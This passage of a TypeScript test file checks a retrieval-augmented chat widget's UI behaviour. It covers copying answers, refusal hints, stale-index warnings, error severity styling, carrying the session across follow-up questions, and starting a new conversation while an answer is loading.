    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    try {
      render(<AnswerView answer={groundedAnswer} client={client} />);
      fireEvent.click(screen.getByRole('button', { name: 'Copy answer' }));
      expect(await screen.findByRole('button', { name: 'Copy failed' })).toHaveAttribute('title', 'Copy failed');
      expect(document.querySelector('.rag-chat__copy-status')).toHaveTextContent(/^Copy failed$/);
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  it('clears the "Copied" timer when the answer unmounts', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
    const { client } = makeClient(() => jsonResponse(404, {}));
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', {
      value: { writeText: vi.fn().mockResolvedValue(undefined) },
      configurable: true,
    });
    try {
      const { unmount } = render(<AnswerView answer={groundedAnswer} client={client} />);
      fireEvent.click(screen.getByRole('button', { name: 'Copy answer' }));
      await act(async () => {
        await Promise.resolve();
      });
      expect(screen.getByRole('button', { name: 'Copied' })).toBeInTheDocument();
      expect(vi.getTimerCount()).toBe(1);

      unmount();
      expect(vi.getTimerCount()).toBe(0);
    } finally {
      vi.useRealTimers();
      if (original) Object.defineProperty(navigator, 'clipboard', original);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  it('gives a not-found refusal a hint on what to try next', async () => {
    const { client } = makeClient(() => jsonResponse(200, refusalAnswer));
    render(<RagChat client={client} />);
    await askQuestion('something totally ungrounded');
    expect(await screen.findByText('Try other words, or name the project or space.')).toBeInTheDocument();
  });
});

describe('<RagChat> index age', () => {
  const index = (over = {}) => ({
    updatedAt: new Date(Date.now() - 3 * 3_600_000).toISOString(),
    stale: false,
    partial: false,
    ...over,
  });
  const askWith = async (body: unknown, status = 200) => {
    const { client } = makeClient(() => jsonResponse(status, body));
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
  };

  it('marks the age line as a warning (amber dot) for a stale index, on an answer and on a refusal', async () => {
    for (const body of [
      { ...groundedAnswer, index: index({ stale: true }) },
      { ...refusalAnswer, index: index({ stale: true }) },
    ]) {
      const { unmount } = render(<RagChat client={makeClient(() => jsonResponse(200, body)).client} />);
      await askQuestion('why is the sky blue?');
      const age = await screen.findByText('Docs last refreshed 3 hours ago');
      expect(age).toHaveClass('rag-chat__index-age--warn');
      unmount();
    }
  });

  it('shows the age under a paused error', async () => {
    await askWith({ error: 'Answering is paused.', kind: 'cost/spend-stop', index: index() }, 429);
    expect(await screen.findByText('Answering is paused.')).toBeTruthy();
    expect(screen.getByText('Docs last refreshed 3 hours ago')).toBeTruthy();
  });
});

describe('<RagChat> error severity', () => {
  it('draws a limit as a warning and a fault without the warning modifier, both as alerts', async () => {
    const cases = [
      { status: 429, kind: 'cost/over-cap', text: 'Daily limit hit.', warning: true },
      { status: 500, kind: 'serving/unexpected', text: 'Something broke.', warning: false },
    ];
    for (const { status, kind, text, warning } of cases) {
      const { client } = makeClient(() => jsonResponse(status, { error: text, kind }));
      const { unmount } = render(<RagChat client={client} />);
      await askQuestion('why is the sky blue?');
      const alert = (await screen.findByText(text)).closest('[role="alert"]');
      expect(alert).toHaveClass('rag-chat__error');
      if (warning) expect(alert).toHaveClass('rag-chat__error--warning');
      else expect(alert).not.toHaveClass('rag-chat__error--warning');
      unmount();
    }
  });
});

// Continuing a conversation. The thread keeps every turn; a follow-up sends
// back the session. "New conversation" is in the widget header: `test/RagChatWidget.test.tsx`.
describe('<RagChat> conversation thread', () => {
  const sessionHeader = (call: RecordedCall | undefined) =>
    (call?.init?.headers as Record<string, string> | undefined)?.['x-rag-session-id'];

  it('keeps earlier turns on screen and continues the session with a follow-up', async () => {
    const { client, calls } = makeClient((call) =>
      call.url.endsWith('/query')
        ? jsonResponse(200, { ...groundedAnswer, sessionId: 'sess-1', traceId: `trace-${calls.length}` })
        : jsonResponse(404, {}),
    );
    render(<RagChat client={client} />);

    await askQuestion('why is the sky blue?');
    // Wait for answer 1 to be in the thread.
    await waitFor(() => expect(screen.getAllByText(/Rayleigh scattering/)).toHaveLength(1));
    await askQuestion('and at sunset?');
    // Wait for answer 2 to be in the thread.
    await waitFor(() => expect(screen.getAllByText(/Rayleigh scattering/)).toHaveLength(2));

    // Both questions and both answers stay in the thread, in order.
    const questions = [...document.querySelectorAll('.rag-chat__question')].map((q) => q.textContent);
    expect(questions).toEqual(['why is the sky blue?', 'and at sunset?']);
    expect(screen.getAllByText(/Rayleigh scattering/)).toHaveLength(2);
    expect(sessionHeader(calls[0])).toBeUndefined();
    expect(sessionHeader(calls[1])).toBe('sess-1');
  });
});

describe('RagChat "New conversation" while an answer loads', () => {
  it('clears the pending question and the loading state, and the late answer does not appear', async () => {
    let release: (r: Response) => void = () => {};
    let calls = 0;
    const fetchImpl = (() => {
      calls += 1;
      if (calls === 1) return Promise.resolve(jsonResponse(200, groundedAnswer));
      return new Promise<Response>((resolve) => {
        release = resolve;
      });
    }) as typeof fetch;
    const client = new RagClient({ apiBaseUrl: () => 'https://api.example.com', fetchImpl });
    let reset: (() => void) | null = null;
    render(
      <RagChat
        client={client}
        onNewConversationChange={(r) => {
          reset = r;
        }}
      />,
    );

    typeAndSubmit('first question');
    await screen.findByText(/Rayleigh scattering/);
    typeAndSubmit('second question');
    expect(await screen.findByRole('button', { name: 'Stop' })).toBeInTheDocument();
    expect(screen.getAllByText('second question')).toHaveLength(1);

    act(() => {
      (reset as (() => void) | null)?.();
    });

    expect(screen.queryByRole('button', { name: 'Stop' })).not.toBeInTheDocument();
    expect(screen.queryByText('second question')).not.toBeInTheDocument();
    await act(async () => {
      release(jsonResponse(200, { ...groundedAnswer, answer: 'LATE ANSWER' }));
    });
    expect(screen.queryByText(/LATE ANSWER/)).not.toBeInTheDocument();
    expect(screen.queryByText('first question')).not.toBeInTheDocument();
  });
});
